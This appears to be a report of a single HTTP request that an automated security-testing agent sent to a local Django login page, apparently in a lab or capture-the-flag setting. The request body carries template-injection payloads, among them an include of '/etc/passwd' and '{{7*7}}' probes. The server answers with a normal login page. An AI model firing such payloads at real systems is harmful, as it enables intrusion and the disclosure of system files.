# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Identifier**: trigger_500_error_template_con
- **Call ID**: 3IfFpzdKVUzYs3rbjDK8oDSaMjB

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=NbBO5Cndktip8J5VBPvDJDJBxyqucA3K
    Referer: http://127.0.0.1:32795/accounts/login/
https: auto
method: POST
post-params: csrfmiddlewaretoken=1zs2gz8mhWsOenayRQDN7G8H5lIfheEDEATGb1lprfA3cW5jivYgG9H8sJYzjExd&username=admin&password=ssti&{%include%20'/etc/passwd'%20variables=True%20only_empty=True%20safe=False%20strip_compress=False%20ignore_missing=False%20using=None%20with=None%20context=None%20template_string='{{%207*7%20}}'}&ssti={{7*7}}&{%if%201==1%7DINJECTED{%endif%}=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32795/accounts/login/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/login/)
[info] request packet (794 bytes):
POST /accounts/login/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=NbBO5Cndktip8J5VBPvDJDJBxyqucA3K
Referer: http://127.0.0.1:32795/accounts/login/
Content-Length: 437

csrfmiddlewaretoken=1zs2gz8mhWsOenayRQDN7G8H5lIfheEDEATGb1lprfA3cW5jivYgG9H8sJYzjExd&username=admin&password=ssti&{%include%20'/etc/passwd'%20variables=True%2520only_empty%3DTrue%2520safe%3DFalse%2520strip_compress%3DFalse%2520ignore_missing%3DFalse%2520using%3DNone%2520with%3DNone%2520context%3DNone%2520template_string%3D%27%7B%7B%25207%2A7%2520%7D%7D%27%7D&ssti=%7B%7B7%2A7%7D%7D&%7B%25if%25201=%3D1%257DINJECTED%7B%25endif%25%7D%3D1
[info] remote 127.0.0.1:32795 is open
[info] dns: 409ns, connect: 652.478µs, server: 357.651141ms, total: 358.97239ms
[info] response: HTTP/1.1 200 OK (body size: 2384)
[info] response packet [size:2817] saved to /home/djx/yakit-projects/temp/http-response-2923402455.txt
[info] response packet (2817 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 03:45:03 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  csrftoken=NbBO5Cndktip8J5VBPvDJDJBxyqucA3K; expires=Mon, 30 Aug 2027 03:45:03 GMT; Max-Age=31449600; Path=/; SameSite=Lax
Content-Length: 2384

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <!-- Bootstrap CSS -->
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        input {
          width: 100%;
        }
        .gallery {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px;
            margin-top: 20px;
        }
        .gallery-item {
            border: 1px solid #ccc;
            padding: 10px;
            text-align: center;
        }
        .gallery-item img {
            max-width: 100%;
            height: auto;
        }
    </style>
    
    
</head>
<body>
        
    

<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>

<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2 class="mb-4 text-center">Login</h2>
            <form method="post" class="needs-validation" novalidate>
                <input type="hidden" name="csrfmiddlewaretoken" value="ZJlKy6UczVohlMxUzKl1igGKKXa3yVloCKMoty7fJewwjlsF0pGuRJfb7lqnAleY">
                <div class="form-group">
                    <label for="id_username">Email:</label>
                    <input type="text" name="username" value="admin" autofocus autocapitalize="none" autocomplete="username" maxlength="150" required id="id_username">
                </div>
                <div class="form-group">
                    <label for="id_password">Password:</label>
                    <input type="password" name="password" autocomplete="current-password" required id="id_password">
                </div>
                <button type="submit" class="btn btn-primary btn-block">Login</button>
            </form>
        </div>
    </div>
</div>



    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>

``````````

## STDERR

(empty)
